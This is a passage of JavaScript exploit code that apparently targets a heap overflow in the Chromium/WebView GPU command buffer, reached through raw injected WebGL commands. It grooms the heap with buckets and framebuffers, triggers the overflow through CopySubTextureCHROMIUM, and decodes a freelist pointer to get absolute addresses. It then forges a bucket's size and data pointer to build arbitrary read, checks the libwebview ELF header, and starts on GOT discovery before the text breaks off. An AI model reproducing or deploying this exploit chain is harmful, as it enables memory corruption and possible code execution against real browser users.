        resOff = resOff - (resOff % 8);
      } else {
        resOff = 0x1000;
      }
      dataOff = resOff + 0x100;
      dataSize = 0x800;
      if (resOff + dataSize + 0x100 > ringSize) { dataSize = 0x400; }
      /* make sure the result slot is zero-initialized (GetBucketStart checks) */
      if (!rawWriteBytes((ringBase + resOff) >>> 0, [0, 0, 0, 0, 0, 0, 0, 0])) {
        sync("injectErr", tag + " zero-write-fail");
        return null;
      }
      var ctx = {
        cmdAddr: cmdAddr, cmdOff: cmdOff, resOff: resOff,
        dataOff: dataOff, dataSize: dataSize, reserved: reserved,
        putBefore: putBefore, calls: calls
      };
      var buf = buildFn(ctx, reserved);
      if (!buf || !padTo(buf, reserved)) {
        sync("injectErr", tag + " build/pad failed len=" + (buf ? buf.w.length : -1) +
             " reserved=" + reserved);
        return null;
      }
      var bytes = [];
      for (var wi = 0; wi < buf.w.length; wi++) {
        var wv = buf.w[wi] >>> 0;
        bytes.push(wv & 255, (wv >>> 8) & 255, (wv >>> 16) & 255, (wv >>> 24) & 255);
      }
      if (!rawWriteBytes(cmdAddr, bytes)) {
        sync("injectErr", tag + " patch-write-fail");
        return null;
      }
      log("inj." + tag, "patched cmd=" + hx(cmdAddr) + " n=" + buf.w.length +
          " put=" + putBefore);
      var ge = gl.getError(); /* flush + wait */
      log("inj." + tag, "flushed=" + ge);
      ctx.glError = ge;
      return ctx;
    }

    function readResult(ctx) {
      var rb = rawReadBytes((ringBase + ctx.resOff) >>> 0, 4);
      if (!rb) return { size: 0, bytes: [] };
      var sz = rd32(rb, 0);
      var n = Math.min(sz, ctx.dataSize, 1024);
      if (n <= 0) return { size: sz, bytes: [] };
      var db = rawReadBytes((ringBase + ctx.dataOff) >>> 0, n);
      return { size: sz, bytes: db || [] };
    }

    /* --- Test 1: benign shader source round trip through raw commands --- */
    var testSrc = "#version 300 es\nvoid main(){}\n";
    var testSrcBytes = [];
    for (var ts = 0; ts < testSrc.length; ts++) testSrcBytes.push(testSrc.charCodeAt(ts));
    var testBucketData = [1, 0, 0, 0, testSrc.length & 255, 0, 0, 0]
      .concat(testSrcBytes).concat([0]);
    var T1B = 100, T1OUT = 101;
    var t1Entries = 3 + 3 + 4 + Math.ceil(testBucketData.length / 4) +
                    3 + 3 + 7;
    var t1ctx = injectBlock("T1", t1Entries, function (ctx, reserved) {
      var b = new RawCmdBuf();
      b.createShader(GL_VERTEX_SHADER, SHADER_ID);
      b.setBucketSize(T1B, testBucketData.length);
      b.setBucketDataImmediate(T1B, 0, testBucketData);
      b.shaderSourceBucket(SHADER_ID, T1B);
      b.getShaderSource(SHADER_ID, T1OUT);
      b.getBucketStart(T1OUT, ringId, ctx.resOff, ctx.dataSize, ringId, ctx.dataOff);
      return b;
    });
    if (!t1ctx) { sync("verdict", "T1_INJECT_FAIL"); return; }
    var t1res = readResult(t1ctx);
    var t1s = "";
    for (var ti = 0; ti < t1res.bytes.length; ti++) {
      var tc = t1res.bytes[ti];
      if (tc === 0) break;
      t1s += (tc >= 32 && tc < 127) ? String.fromCharCode(tc) : ".";
    }
    var t1ok = (t1res.size === testSrc.length + 1) &&
               (t1res.bytes.length >= testSrc.length + 1);
    if (t1ok) {
      for (var tj = 0; tj < testSrc.length; tj++) {
        if (t1res.bytes[tj] !== testSrc.charCodeAt(tj)) { t1ok = false; break; }
      }
      if (t1ok && t1res.bytes[testSrc.length] !== 0) t1ok = false;
    }
    sync("test1", "size=" + t1res.size + " want=" + (testSrc.length + 1) +
         " glErr=" + t1ctx.glError + " ok=" + t1ok + " str=" + t1s.slice(0, 120));
    if (!t1ok) {
      sync("verdict", "T1_ROUNDTRIP_FAIL size=" + t1res.size);
      return;
    }
    sync("test1ok", "raw command injection + ring shm readback works");

    /* ---------- T2-F raw-copy exploit ----------
       Raw textures + CopySubTextureCHROMIUM reach prepareUnpackBuffer() with
       no Blink allocations between the slot frees and the vulnerable
       new uint8_t[width*height*4] readback allocation. */
    RawCmdBuf.prototype.getBucketData = function (bucket, offset, size, shmId, shmOff) {
      this.u32(cmdHeader(6, 6));
      this.u32(bucket); this.u32(offset); this.u32(size);
      this.u32(shmId); this.u32(shmOff);
    };
    var CMD_ACTIVE_TEXTURE = 256, CMD_BIND_TEXTURE = 265;
    var CMD_BIND_FRAMEBUFFER = 262, CMD_BIND_RENDERBUFFER = 263;
    var CMD_FRAMEBUFFER_RENDERBUFFER = 323, CMD_FRAMEBUFFER_TEXTURE_2D = 324;
    var CMD_GET_FRAMEBUFFER_ATTACHMENT_PARAMETERIV = 348;
    var CMD_GEN_FRAMEBUFFERS_IMM = 329, CMD_GEN_RENDERBUFFERS_IMM = 330;
    var CMD_GEN_TEXTURES_IMM = 332, CMD_GET_INTEGERV = 352;
    var CMD_PIXEL_STOREI = 395, CMD_READ_PIXELS = 398;
    var CMD_RENDERBUFFER_STORAGE = 400, CMD_TEX_IMAGE_2D = 424;
    var CMD_COPY_SUB_TEXTURE = 536;
    var GL_TEXTURE_2D = 0x0DE1, GL_TEXTURE0 = 0x84C0;
    var GL_PACK_ALIGNMENT = 0x0D05;
    var GL_FRAMEBUFFER = 0x8D40, GL_RENDERBUFFER = 0x8D41;
    var GL_COLOR_ATTACHMENT0 = 0x8CE0;
    var GL_RGBA8 = 0x8058, GL_RGBA = 0x1908, GL_UNSIGNED_BYTE = 0x1401;
    var GL_FLOAT = 0x1406;
    var RGB9_E5 = 0x8C3D, RGB = 0x1907, HALF_FLOAT = 0x140B;
    RawCmdBuf.prototype.activeTexture = function (unit) {
      this.u32(cmdHeader(CMD_ACTIVE_TEXTURE, 2)); this.u32(unit);
    };
    RawCmdBuf.prototype.bindTexture = function (target, tex) {
      this.u32(cmdHeader(CMD_BIND_TEXTURE, 3)); this.u32(target); this.u32(tex);
    };
    RawCmdBuf.prototype.genTextures = function (ids) {
      this.u32(cmdHeader(CMD_GEN_TEXTURES_IMM, 2 + ids.length));
      this.u32(ids.length);
      for (var i = 0; i < ids.length; i++) this.u32(ids[i]);
    };
    RawCmdBuf.prototype.texImage2D = function (target, level, internalformat,
        width, height, format, type, shmId, shmOff) {
      this.u32(cmdHeader(CMD_TEX_IMAGE_2D, 10));
      this.u32(target); this.u32(level); this.u32(internalformat);
      this.u32(width); this.u32(height); this.u32(format); this.u32(type);
      this.u32(shmId); this.u32(shmOff);
    };
    RawCmdBuf.prototype.copySubTextureCHROMIUM = function (srcId, srcLevel,
        dstTarget, dstId, dstLevel, xoff, yoff, x, y, w, h,
        flipY, premul, unpremul) {
      this.u32(cmdHeader(CMD_COPY_SUB_TEXTURE, 15));
      this.u32(srcId); this.u32(srcLevel); this.u32(dstTarget); this.u32(dstId);
      this.u32(dstLevel); this.u32(xoff); this.u32(yoff); this.u32(x);
      this.u32(y); this.u32(w); this.u32(h);
      this.u32(flipY); this.u32(premul); this.u32(unpremul);
    };
    RawCmdBuf.prototype.genFramebuffers = function (ids) {
      this.u32(cmdHeader(CMD_GEN_FRAMEBUFFERS_IMM, 2 + ids.length));
      this.u32(ids.length);
      for (var i = 0; i < ids.length; i++) this.u32(ids[i]);
    };
    RawCmdBuf.prototype.genRenderbuffers = function (ids) {
      this.u32(cmdHeader(CMD_GEN_RENDERBUFFERS_IMM, 2 + ids.length));
      this.u32(ids.length);
      for (var i = 0; i < ids.length; i++) this.u32(ids[i]);
    };
    RawCmdBuf.prototype.bindFramebuffer = function (target, fb) {
      this.u32(cmdHeader(CMD_BIND_FRAMEBUFFER, 3));
      this.u32(target); this.u32(fb);
    };
    RawCmdBuf.prototype.getFramebufferAttachmentParameteriv = function (
        target, attachment, pname, shmId, shmOff) {
      this.u32(cmdHeader(CMD_GET_FRAMEBUFFER_ATTACHMENT_PARAMETERIV, 6));
      this.u32(target); this.u32(attachment); this.u32(pname);
      this.u32(shmId); this.u32(shmOff);
    };
    RawCmdBuf.prototype.bindRenderbuffer = function (target, rb) {
      this.u32(cmdHeader(CMD_BIND_RENDERBUFFER, 3));
      this.u32(target); this.u32(rb);
    };
    RawCmdBuf.prototype.renderbufferStorage = function (target, internalformat,
        w, h) {
      this.u32(cmdHeader(CMD_RENDERBUFFER_STORAGE, 5));
      this.u32(target); this.u32(internalformat); this.u32(w); this.u32(h);
    };
    RawCmdBuf.prototype.framebufferRenderbuffer = function (target, attachment,
        rbtarget, rb) {
      this.u32(cmdHeader(CMD_FRAMEBUFFER_RENDERBUFFER, 5));
      this.u32(target); this.u32(attachment); this.u32(rbtarget); this.u32(rb);
    };
    RawCmdBuf.prototype.framebufferTexture2D = function (target, attachment,
        textarget, texture, level) {
      this.u32(cmdHeader(CMD_FRAMEBUFFER_TEXTURE_2D, 6));
      this.u32(target); this.u32(attachment); this.u32(textarget);
      this.u32(texture); this.u32(level);
    };
    RawCmdBuf.prototype.readPixels = function (x, y, w, h, format, type,
        pixelsShmId, pixelsShmOff, resultShmId, resultShmOff, async) {
      this.u32(cmdHeader(CMD_READ_PIXELS, 12));
      this.u32(x); this.u32(y); this.u32(w); this.u32(h);
      this.u32(format); this.u32(type);
      this.u32(pixelsShmId); this.u32(pixelsShmOff);
      this.u32(resultShmId); this.u32(resultShmOff); this.u32(async);
    };
    RawCmdBuf.prototype.pixelStorei = function (pname, param) {
      this.u32(cmdHeader(CMD_PIXEL_STOREI, 3));
      this.u32(pname); this.u32(param);
    };
    RawCmdBuf.prototype.getIntegerv = function (pname, shmId, shmOff) {
      this.u32(cmdHeader(CMD_GET_INTEGERV, 4));
      this.u32(pname); this.u32(shmId); this.u32(shmOff);
    };

    var SRC5 = 0x6101, DST5 = 0x6102, SRC7 = 0x6103, DST7 = 0x6104;
    var pixOff = (ringSize - 0x8000) >>> 0;
    function putWhite(n) {
      var b = [];
      for (var i = 0; i < n; i++) b.push(255);
      return rawWriteBytes((ringBase + pixOff) >>> 0, b);
    }
    function setupRawPair(tag, srcId, dstId, h) {
      if (!putWhite(h * 4)) { sync(tag + ".pix", "white-write-fail"); return false; }
      var setup = injectBlock(tag, 32, function (c) {
        var b = new RawCmdBuf();
        b.genTextures([srcId, dstId]);
        b.activeTexture(GL_TEXTURE0);
        b.bindTexture(GL_TEXTURE_2D, srcId);
        b.texImage2D(GL_TEXTURE_2D, 0, GL_RGBA8, 1, h, GL_RGBA,
                     GL_UNSIGNED_BYTE, ringId, pixOff);
        b.bindTexture(GL_TEXTURE_2D, dstId);
        b.texImage2D(GL_TEXTURE_2D, 0, RGB9_E5, 1, h, RGB, HALF_FLOAT, 0, 0);
        return b;
      });
      if (!setup) { sync(tag + ".err", "setup-inject-fail"); return false; }
      sync(tag + ".setup", "ok=true ge=" +
           (setup.glError === undefined ? "?" : setup.glError));
      return true;
    }
    var ok5 = setupRawPair("tex5", SRC5, DST5, 5);
    var ok7 = setupRawPair("tex7", SRC7, DST7, 7);
    if (!ok5 || !ok7) { sync("verdict", "RAWTEX_SETUP_FAIL"); return; }
    gl.pixelStorei(gl.PACK_ALIGNMENT, 4);
    var warm5 = injectBlock("tex5W", 15, function (c) {
      var b = new RawCmdBuf();
      b.copySubTextureCHROMIUM(SRC5, 0, GL_TEXTURE_2D, DST5, 0,
                               0, 0, 0, 0, 1, 5, 0, 0, 0);
      return b;
    });
    var geW5 = gl.getError();
    sync("tex5.warm", "ok=" + !!warm5 + " ge=" +
         (warm5 ? warm5.glError : "?") + " ge2=" + geW5);

    var warm7 = injectBlock("tex7W", 15, function (c) {
      var b = new RawCmdBuf();
      b.copySubTextureCHROMIUM(SRC7, 0, GL_TEXTURE_2D, DST7, 0,
                               0, 0, 0, 0, 1, 7, 0, 0, 0);
      return b;
    });
    var geW7 = gl.getError();
    sync("tex7.warm", "ok=" + !!warm7 + " ge=" +
         (warm7 ? warm7.glError : "?") + " ge2=" + geW7);

    /* ---------- T2-F exploit: size_ forge -> libwebview base -> absolute R/W ----------
       PAT uses a chronological T,T,H bucket32 pattern so freed H data slots
       have target Bucket objects at +0x20.  After FBO setup we pre-create
       E1/E2 buckets, drain residual bucket32 holes with dummies, then allocate
       per pair:  P_i (RenderbufferAttachment), X_i (bucket32 Bucket object with
       size_=4), E1_i data, E2_i data, D_i (target T_i data).  In a clean span
       the forward layout from D_i is:
         +0x00 D_i   +0x20 E2_i   +0x40 E1_i   +0x60 X_i   +0x80 P_i
       Markers 'MD'/'ME'/'MF' identify D/E buckets.  After the forge, free two
       marked adjacent buckets A then B and read B's bswap-encoded freelist next
       pointer to recover the absolute address of D_i.
       Then overwrite the identified X helper Bucket object's size_/data_ via
       relative SetBucketDataImmediate so its ID becomes an absolute-address
       Bucket, query HX ids to find which helper changed, and read the ELF
       header at libwebview base. */
    function bswap32(x) {
      x = x >>> 0;
      return (((x & 0xff) << 24) | ((x & 0xff00) << 8) |
              ((x >>> 8) & 0xff00) | ((x >>> 24) & 0xff)) >>> 0;
    }
    function u64bytes(v) {
      v = BigInt.asUintN(64, v);
      var a = [];
      for (var i = 0; i < 8; i++) { a.push(Number(v & 255n)); v >>= 8n; }
      return a;
    }
    function attemptExploit(tag, dataSize, Hbase, Tbase, drnBase, dummyBase,
                            Obase, E1base, E2base, HXbase, fboBase, rbId) {
      var PAIR_N = 160, T_COUNT = 320, FREE_PAIR = 128, HOLE_N = 8;
      var GROOM_N = 8, FBO_TOTAL = GROOM_N + T_COUNT;
      sync(tag + ".begin", "dataSize=" + dataSize + " T=" + Tbase +
           " E1=" + E1base + " E2=" + E2base + " HX=" + HXbase);

      var pre = injectBlock(tag + "PRE", PAIR_N * 3, function (c) {
        var b = new RawCmdBuf();
        for (var i = 0; i < PAIR_N; i++) b.setBucketSize(Hbase + i, 0);
        return b;
      });
      if (!pre) return { err: "PRE" };

      var drn = injectBlock(tag + "DRN", 700 * 3, function (c) {
        var b = new RawCmdBuf();
        for (var i = 0; i < 700; i++) b.setBucketSize(drnBase + i, 20);
        return b;
      });
      if (!drn) return { err: "DRN" };

      /* T,T,H chronological bucket32 pattern. */
      var pat = injectBlock(tag + "PAT", PAIR_N * 9, function (c) {
        var b = new RawCmdBuf();
        for (var p = 0; p < PAIR_N; p++) {
          b.setBucketSize(Tbase + 2 * p, 0);
          b.setBucketSize(Tbase + 2 * p + 1, 0);
          b.setBucketSize(Hbase + p, 20);
        }
        return b;
      });
      if (!pat) return { err: "PAT" };

      var fboIds = [];
      for (var fi = 0; fi < FBO_TOTAL; fi++) fboIds.push(fboBase + fi);
      var fboCtx = injectBlock(tag + "FBO",
        2 + fboIds.length + 3 + 3 + 5 + GROOM_N * 8, function (c) {
        var b = new RawCmdBuf();
        b.genFramebuffers(fboIds);
        b.genRenderbuffers([rbId]);
        b.bindRenderbuffer(GL_RENDERBUFFER, rbId);
        b.renderbufferStorage(GL_RENDERBUFFER, GL_RGBA8, 4, 4);
        for (var g = 0; g < GROOM_N; g++) {
          b.bindFramebuffer(GL_FRAMEBUFFER, fboBase + g);
          b.framebufferRenderbuffer(GL_FRAMEBUFFER, GL_COLOR_ATTACHMENT0,
                                    GL_RENDERBUFFER, rbId);
        }
        return b;
      });
      if (!fboCtx) return { err: "FBO" };

      /* Pre-create E1/E2 Bucket objects (size 0) so pair loop data allocations
         are one bucket32 slot each. */
      var eCtx = injectBlock(tag + "E", T_COUNT * 6, function (c) {
        var b = new RawCmdBuf();
        for (var i = 0; i < T_COUNT; i++) {
          b.setBucketSize(E1base + i, 0);
          b.setBucketSize(E2base + i, 0);
        }
        return b;
      });
      if (!eCtx) return { err: "E" };

      /* Drain residual target-bucket holes and pre-create O buckets. */
      var DRAIN2_N = 600;
      var drain2 = injectBlock(tag + "DRN2",
        (HOLE_N - 1) * 3 + DRAIN2_N * 3, function (c) {
        var b = new RawCmdBuf();
        for (var o = 0; o < HOLE_N - 1; o++) b.setBucketSize(Obase + o, 0);
        for (var d = 0; d < DRAIN2_N; d++) {
          b.setBucketSize(dummyBase + d, dataSize);
        }
        return b;
      });
      if (!drain2) return { err: "DRN2" };

      /* Pair loop: P_i, X_i(helper Bucket size4), E1_i, E2_i, D_i. */
      var pairErr = 0, pairErrBase = -1;
      for (var base = 0; base < T_COUNT; base += 64) {
        var chunk = Math.min(64, T_COUNT - base);
        var pairCtx = injectBlock(tag + "P" + base, chunk * 20,
          (function (base, chunk, fboBase, Tbase, E1base, E2base, HXbase, dataSize) {
            return function (c) {
              var b = new RawCmdBuf();
              for (var k = 0; k < chunk; k++) {
                var i = base + k;
                b.bindFramebuffer(GL_FRAMEBUFFER, fboBase + GROOM_N + i);
                b.framebufferRenderbuffer(GL_FRAMEBUFFER, GL_COLOR_ATTACHMENT0,
                                          GL_RENDERBUFFER, rbId);
                b.setBucketSize(HXbase + i, 4);
                b.setBucketSize(E1base + i, dataSize);
                b.setBucketSize(E2base + i, dataSize);
                b.setBucketSize(Tbase + i, dataSize);
              }
              return b;
            };
          })(base, chunk, fboBase, Tbase, E1base, E2base, HXbase, dataSize));
        if (!pairCtx) return { err: "PAIR base=" + base };
        if (pairCtx.glError && !pairErr) { pairErr = pairCtx.glError; pairErrBase = base; }
      }
      sync(tag + ".pairs", "n=" + T_COUNT + " ge=" + pairErr +
           " geBase=" + pairErrBase);

      /* Mark D ('MD'), E1 ('ME'), E2 ('MF') first words with index. */
      function markFamily(sub, bbase) {
        return injectBlock(tag + "DM" + sub, T_COUNT * 5, function (c) {
          var b = new RawCmdBuf();
          for (var i = 0; i < T_COUNT; i++) {
            b.setBucketDataImmediate(bbase + i, 0,
              [0x4d, sub, i & 255, (i >> 8) & 255]);
          }
          return b;
        });
      }
      var dmD = markFamily(0x44, Tbase);
      var dmE1 = markFamily(0x45, E1base);
      var dmE2 = markFamily(0x46, E2base);
      if (!dmD || !dmE1 || !dmE2) return { err: "DM" };

      /* Trigger walk: free H121..H128 ascending (head H128), then alternate a
         1x5 copy with a persistent O allocation to test 8 distinct H slots. */
      var giOff = (ringSize - 0x4000) >>> 0;
      rawWriteBytes((ringBase + giOff) >>> 0, [0, 0, 0, 0, 0, 0, 0, 0]);
      var doErr = 0, doOk = false, packVal = -1;
      var doEntries = HOLE_N * 3 + 3 + 4 + HOLE_N * 15 + (HOLE_N - 1) * 3;
      var doCtx = injectBlock(tag + "DO", doEntries, function (c) {
        var b = new RawCmdBuf();
        for (var h = 0; h < HOLE_N; h++) {
          b.setBucketSize(Hbase + FREE_PAIR - (HOLE_N - 1) + h, 0);
        }
        b.pixelStorei(GL_PACK_ALIGNMENT, 8);
        b.getIntegerv(GL_PACK_ALIGNMENT, ringId, giOff);
        for (var step = 0; step < HOLE_N; step++) {
          b.copySubTextureCHROMIUM(SRC5, 0, GL_TEXTURE_2D, DST5, 0,
                                   0, 0, 0, 0, 1, 5, 0, 0, 0);
          if (step < HOLE_N - 1) b.setBucketSize(Obase + step, 20);
        }
        return b;
      });
      gl.pixelStorei(gl.PACK_ALIGNMENT, 4);
      var geReset = gl.getError();
      var giB = rawReadBytes((ringBase + giOff) >>> 0, 8);
      if (doCtx) { doOk = true; doErr = doCtx.glError; }
      if (giB) packVal = rd32(giB, 4);
      sync(tag + ".trig", "ok=" + doOk + " ge=" + doErr + " rst=" + geReset +
           " packVal=" + packVal);
      if (!doCtx) return { err: "DO" };

      /* Query T_i sizes. */
      var sizeOutBase = (ringSize - 0x7000) >>> 0;
      var sizeZ = [];
      for (var sz = 0; sz < T_COUNT * 4; sz++) sizeZ.push(0);
      if (!rawWriteBytes((ringBase + sizeOutBase) >>> 0, sizeZ)) {
        return { err: "SIZE_ZERO" };
      }
      var qs = injectBlock(tag + "QS", T_COUNT * 7, function (c) {
        var b = new RawCmdBuf();
        for (var i = 0; i < T_COUNT; i++) {
          b.getBucketStart(Tbase + i, ringId, sizeOutBase + i * 4, 0, 0, 0);
        }
        return b;
      });
      if (!qs) return { err: "QS" };
      var sb = rawReadBytes((ringBase + sizeOutBase) >>> 0, T_COUNT * 4);
      if (!sb) return { err: "QS_READ" };
      var badIdx = [], badStr = [];
      for (var i = 0; i < T_COUNT; i++) {
        var sv = rd32(sb, i * 4);
        if (sv !== dataSize) {
          badIdx.push(i);
          badStr.push((Tbase + i) + ":0x" + hx8(sv));
        }
      }
      sync(tag + ".sizes", "n=" + T_COUNT + " bad=" + badIdx.length + " " +
           badStr.slice(0, 8).join(" "));
      if (!badIdx.length) return { err: "NO_CORRUPT", bad: 0 };

      var leakOutBase = (ringSize - 0x6000) >>> 0;
      var leakLen = 1024;
      var lz = [];
      for (var lzi = 0; lzi < leakLen; lzi++) lz.push(0);
      var tries = Math.min(4, badIdx.length);
      var cand = null;
      var candidates = [];
      for (var ti2 = 0; ti2 < tries && !cand; ti2++) {
        var idx2 = badIdx[ti2];
        var cid = Tbase + idx2;
        rawWriteBytes((ringBase + leakOutBase) >>> 0, lz);
        var leakCtx = injectBlock(tag + "L" + ti2, 6, (function (cid) {
          return function (c) {
            var b = new RawCmdBuf();
            b.getBucketData(cid, 0, leakLen, ringId, leakOutBase);
            return b;
          };
        })(cid));
        if (!leakCtx) return { err: "LEAK", corruptId: cid };
        var leak = rawReadBytes((ringBase + leakOutBase) >>> 0, leakLen);
        if (!leak) return { err: "LEAK_READ", corruptId: cid };
        var qw = "";
        for (var qo = 0; qo < leakLen; qo += 8) {
          var lo = rd32(leak, qo), hi = rd32(leak, qo + 4);
          if (qo) qw += " ";
          qw += "0x" + qo.toString(16) + ":" +
                ("00000000" + hi.toString(16)).slice(-8) +
                ("00000000" + lo.toString(16)).slice(-8);
        }
        sync(tag + ".q" + ti2, qw.slice(0, 660));

        var libBase = 0n, vptrOff = -1, vptrVal = 0n;
        for (var so = 0; so + 8 <= leakLen; so += 8) {
          var pla = rd32(leak, so), phi = rd32(leak, so + 4);
          var l12 = pla & 0xfff;
          if (l12 === 0x63c || l12 === 0x6ac) {
            var pv = (BigInt(phi) << 32n) | BigInt(pla);
            if (pv > 0x10000n && pv < (1n << 52n)) {
              var off = (l12 === 0x63c) ? 0x77f63cn : 0x77f6acn;
              var lb = pv - off;
              if ((lb & 0xfffn) === 0n) {
                libBase = lb; vptrOff = so; vptrVal = pv; break;
              }
            }
          }
        }
        var markers = [];
        for (var mo = 0; mo + 4 <= leakLen; mo += 32) {
          if (leak[mo] === 0x4d) {
            var fam = leak[mo + 1];
            var mi = (leak[mo + 2] | (leak[mo + 3] << 8)) >>> 0;
            if (mi < T_COUNT && (fam === 0x44 || fam === 0x45 || fam === 0x46)) {
              var mb = fam === 0x44 ? Tbase : (fam === 0x45 ? E1base : E2base);
              markers.push({ off: mo, id: mb + mi, idx: mi, fam: fam });
            }
          }
        }
        var helperOff = -1, helperPtr = 0n;
        for (var ho = 0; ho + 16 <= leakLen; ho += 32) {
          if (rd32(leak, ho) === 4 && rd32(leak, ho + 4) === 0) {
            var dlo = rd32(leak, ho + 8), dhi = rd32(leak, ho + 12);
            var hp = (BigInt(dhi) << 32n) | BigInt(dlo);
            if (hp > 0x100000000n && hp < 0x800000000000n &&
                (hp & 0xfn) === 0n) {
              helperOff = ho; helperPtr = hp; break;
            }
          }
        }
        var mstr = markers.map(function (m) {
          return "0x" + m.off.toString(16) + ":0x" + m.fam.toString(16) +
                 "/" + m.id;
        }).join(",");
        sync(tag + ".scan" + ti2, "idx=" + idx2 + " id=" + cid +
             " libbase=" + (libBase ? ("0x" + libBase.toString(16)) : "0") +
             " vptrOff=0x" + vptrOff.toString(16) +
             " helper=0x" + helperOff.toString(16) +
             " hx=" + (helperPtr ? ("0x" + helperPtr.toString(16)) : "0") +
             " marks=" + mstr.slice(0, 260));
        var freeMarkers = markers.filter(function (m) {
          return m.off > 0 && m.id !== cid;
        });
        if (libBase && freeMarkers.length >= 2 && helperOff >= 0) {
          cand = { idx: idx2, cid: cid, libBase: libBase, leak: leak,
                   helperOff: helperOff, helperPtr: helperPtr,
                   vptrOff: vptrOff, vptrVal: vptrVal,
                   markers: freeMarkers };
        }
        candidates.push({ idx: idx2, libBase: libBase,
                          markers: freeMarkers.length, helperOff: helperOff });
      }

      if (!cand) {
        var cstr = candidates.map(function (c) {
          return c.idx + ":lb=" + (c.libBase ? "1" : "0") +
                 ":m=" + c.markers + ":h=" + c.helperOff;
        }).join(" ");
        return { err: "NO_CAND", details: cstr };
      }

      var A = cand.markers[0], B = cand.markers[1];
      if (A.id === B.id) return { err: "SAME_AB", details: A.id };
      var freeCtx = injectBlock(tag + "FREE", 6, function (c) {
        var b = new RawCmdBuf();
        b.setBucketSize(A.id, 0);
        b.setBucketSize(B.id, 0);
        return b;
      });
      if (!freeCtx) return { err: "FREE" };

      /* B is now tcache head and its encoded next pointer is A's slot. */
      var encOff = (ringSize - 0x5800) >>> 0;
      rawWriteBytes((ringBase + encOff) >>> 0, [0, 0, 0, 0, 0, 0, 0, 0]);
      var encCtx = injectBlock(tag + "ENC", 6, (function (B, cid) {
        return function (c) {
          var b = new RawCmdBuf();
          b.getBucketData(cid, B.off, 8, ringId, encOff);
          return b;
        };
      })(B, cand.cid));
      if (!encCtx) return { err: "ENC" };
      var enc = rawReadBytes((ringBase + encOff) >>> 0, 8);
      if (!enc) return { err: "ENC_READ" };
      var encLo = rd32(enc, 0), encHi = rd32(enc, 4);
      var aAbs = (BigInt(bswap32(encLo)) << 32n) | BigInt(bswap32(encHi));
      var dAbs = aAbs - BigInt(A.off);
      sync(tag + ".addr", "A=0x" + A.off.toString(16) + "/" + A.id +
           " B=0x" + B.off.toString(16) + "/" + B.id +
           " enc=" + toHexBytes(enc, 0, 8) + " aAbs=0x" + aAbs.toString(16) +
           " dAbs=0x" + dAbs.toString(16));
      if (!(dAbs > 0x100000000n && dAbs < 0x800000000000n &&
            (dAbs & 0x1fn) === 0n)) {
        return { err: "BAD_DABS", details: "0x" + dAbs.toString(16) };
      }

      /* Overwrite helper Bucket X: size_=0x7fffffff, data_=D_abs. */
      var forgedSize = 0x7fffffffn;
      var payload = u64bytes(forgedSize).concat(u64bytes(dAbs));
      var hwCtx = injectBlock(tag + "HWR", 8, (function (cid, ho, payload) {
        return function (c) {
          var b = new RawCmdBuf();
          b.setBucketDataImmediate(cid, ho, payload);
          return b;
        };
      })(cand.cid, cand.helperOff, payload));
      if (!hwCtx) return { err: "HWR" };

      /* Query helper ids to learn which Bucket object was overwritten. */
      var helpSizeBase = (ringSize - 0x5000) >>> 0;
      var hz = [];
      for (var hzi = 0; hzi < T_COUNT * 4; hzi++) hz.push(0);
      if (!rawWriteBytes((ringBase + helpSizeBase) >>> 0, hz)) {
        return { err: "HQS_ZERO" };
      }
      var hqs = injectBlock(tag + "HQS", T_COUNT * 7, function (c) {
        var b = new RawCmdBuf();
        for (var i = 0; i < T_COUNT; i++) {
          b.getBucketStart(HXbase + i, ringId, helpSizeBase + i * 4, 0, 0, 0);
        }
        return b;
      });
      if (!hqs) return { err: "HQS" };
      var hsb = rawReadBytes((ringBase + helpSizeBase) >>> 0, T_COUNT * 4);
      if (!hsb) return { err: "HQS_READ" };
      var helperIdx = -1;
      for (var hi = 0; hi < T_COUNT; hi++) {
        if (rd32(hsb, hi * 4) === 0x7fffffff) { helperIdx = hi; break; }
      }
      if (helperIdx < 0) return { err: "HELPER_NOT_FOUND",
                                  dAbs: "0x" + dAbs.toString(16) };
      var helperId = HXbase + helperIdx;

      /* Verify absolute read of D_abs through the helper bucket. */
      rawWriteBytes((ringBase + leakOutBase) >>> 0, lz);
      var vrfCtx = injectBlock(tag + "VRF", 6, (function (helperId) {
        return function (c) {
          var b = new RawCmdBuf();
          b.getBucketData(helperId, 0, 32, ringId, leakOutBase);
          return b;
        };
      })(helperId));
      if (!vrfCtx) return { err: "VRF" };
      var vrf = rawReadBytes((ringBase + leakOutBase) >>> 0, 32);
      var vrfOk = false;
      if (vrf) {
        vrfOk = true;
        for (var vi = 0; vi < 20; vi++) if (vrf[vi] !== cand.leak[vi]) vrfOk = false;
      }
      sync(tag + ".vrf", "helperId=" + helperId + " idx=" + helperIdx +
           " ok=" + vrfOk + " hex=" + (vrf ? toHexBytes(vrf, 0, 16) : "FAIL"));

      /* Repoint helper data_ to libwebview base and read the ELF header. */
      var payload2 = u64bytes(forgedSize).concat(u64bytes(cand.libBase));
      var hw2 = injectBlock(tag + "HWR2", 8, (function (cid, ho, payload2) {
        return function (c) {
          var b = new RawCmdBuf();
          b.setBucketDataImmediate(cid, ho, payload2);
          return b;
        };
      })(cand.cid, cand.helperOff, payload2));
      if (!hw2) return { err: "HWR2" };
      rawWriteBytes((ringBase + leakOutBase) >>> 0, lz);
      var elfCtx = injectBlock(tag + "ELF", 6, (function (helperId) {
        return function (c) {
          var b = new RawCmdBuf();
          b.getBucketData(helperId, 0, 64, ringId, leakOutBase);
          return b;
        };
      })(helperId));
      if (!elfCtx) return { err: "ELF" };
      var elf = rawReadBytes((ringBase + leakOutBase) >>> 0, 64);
      var elfOk = !!(elf && elf[0] === 0x7f && elf[1] === 0x45 &&
                     elf[2] === 0x4c && elf[3] === 0x46);
      sync(tag + ".elf", "ok=" + elfOk + " hex=" +
           (elf ? toHexBytes(elf, 0, 32) : "FAIL"));
      if (!elfOk || !vrfOk) {
        return { err: "ARB_READ_BAD", elfOk: elfOk, vrfOk: vrfOk,
                 dAbs: "0x" + dAbs.toString(16), helperId: helperId,
                 libBase: "0x" + cand.libBase.toString(16) };
      }

      /* ---------- ELF parsing / GOT discovery over absolute read ---------- */
      var arbBase = (ringSize - 0x10000) >>> 0;
      function absRead(addr, len) {
        if (len <= 0 || len > 0x10000) return null;
        var ctx = injectBlock("AR", 12, (function (addr, len) {
          return function (c) {
            var b = new RawCmdBuf();
            b.setBucketDataImmediate(cand.cid, cand.helperOff + 8, u64bytes(addr));
            b.getBucketData(helperId, 0, len, ringId, arbBase);
            return b;
          };
        })(addr, len), true);
        if (!ctx) return null;
        var out = [];
        for (var off = 0; off < len; off += 0x4000) {
